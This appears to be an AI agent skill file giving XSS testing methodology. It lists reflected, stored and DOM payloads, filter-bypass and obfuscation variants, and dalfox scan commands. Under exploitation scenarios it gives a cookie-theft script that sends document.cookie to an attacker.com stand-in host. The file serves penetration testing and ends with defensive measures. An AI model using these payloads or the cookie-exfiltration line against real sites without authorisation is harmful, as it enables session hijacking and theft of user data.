---
name: xss-testing
description: "Professional techniques and methodology for XSS (Cross-Site Scripting) testing."
metadata:
  version: "1.0.0"
  tags: [penetration-testing, red-team]
---

# XSS Testing

## Overview

Cross-Site Scripting (XSS) allows attackers to execute malicious JavaScript code in a victim's browser. This skill covers testing methods for reflected, stored, and DOM-based XSS.

## XSS Types

### 1. Reflected XSS
- Malicious script is passed through URL parameters
- The server directly returns a response containing the script
- Requires the user to click a malicious link

### 2. Stored XSS
- Malicious script is stored on the server (database, files, etc.)
- All users who visit the affected page will execute the script
- Greater scope of impact

### 3. DOM-based XSS
- Client-side JavaScript handles user input improperly
- Does not involve server-side processing
- Triggered by modifying the DOM structure

## Testing Methods

### Basic Payloads
```javascript
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
```

### Filter Bypass

#### Case Variation Bypass
```javascript
<ScRiPt>alert('XSS')</ScRiPt>
```

#### Encoding Bypass
```javascript
%3Cscript%3Ealert('XSS')%3C/script%3E
&#60;script&#62;alert('XSS')&#60;/script&#62;
```

#### Event Handlers
```javascript
<img src=x onerror=alert(String.fromCharCode(88,83,83))>
<div onmouseover=alert('XSS')>hover</div>
<input onfocus=alert('XSS') autofocus>
```

#### Pseudo-protocols
```javascript
<a href="javascript:alert('XSS')">click</a>
<iframe src="javascript:alert('XSS')">
```

### Advanced Bypass Techniques

#### Using String.fromCharCode
```javascript
<script>alert(String.fromCharCode(88,83,83))</script>
```

#### Using eval and atob
```javascript
<script>eval(atob('YWxlcnQoJ1hTUycp'))</script>
```

#### Using HTML Entities
```javascript
&#60;script&#62;alert('XSS')&#60;/script&#62;
```

## Tool Usage

### dalfox
```bash
# Basic scan
dalfox url "http://target.com/page?q=test"

# Specify parameter
dalfox url "http://target.com/page" -d "q=test" -X POST

# Use custom payloads
dalfox url "http://target.com/page?q=test" --custom-payload payloads.txt
```

### Burp Suite
- Use the Intruder module for batch testing
- Use Repeater for manual testing
- Use Scanner for automated detection

### Browser Console
- Test DOM-based XSS
- Inspect the JavaScript execution environment
- Debug payloads

## Verification and Exploitation

### Verification Steps
1. Confirm that the payload is executed
2. Check whether it is filtered or encoded
3. Test different contexts (HTML, JavaScript, attributes, etc.)
4. Assess impact (cookie theft, session hijacking, etc.)

### Exploitation Scenarios
- Cookie theft: `<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>`
- Keylogging: inject keyboard event listeners
- Phishing attacks: forge login forms
- Session hijacking: obtain user session tokens

## Reporting Key Points

- XSS type (reflected/stored/DOM)
- Trigger location and parameter
- Complete POC
- Impact assessment
- Remediation recommendations (output encoding, CSP policy, etc.)

## Defensive Measures

- Input validation and filtering
- Output encoding (HTML, JavaScript, URL)
- Content Security Policy (CSP)
- HttpOnly cookie flag
- Use secure frameworks and libraries
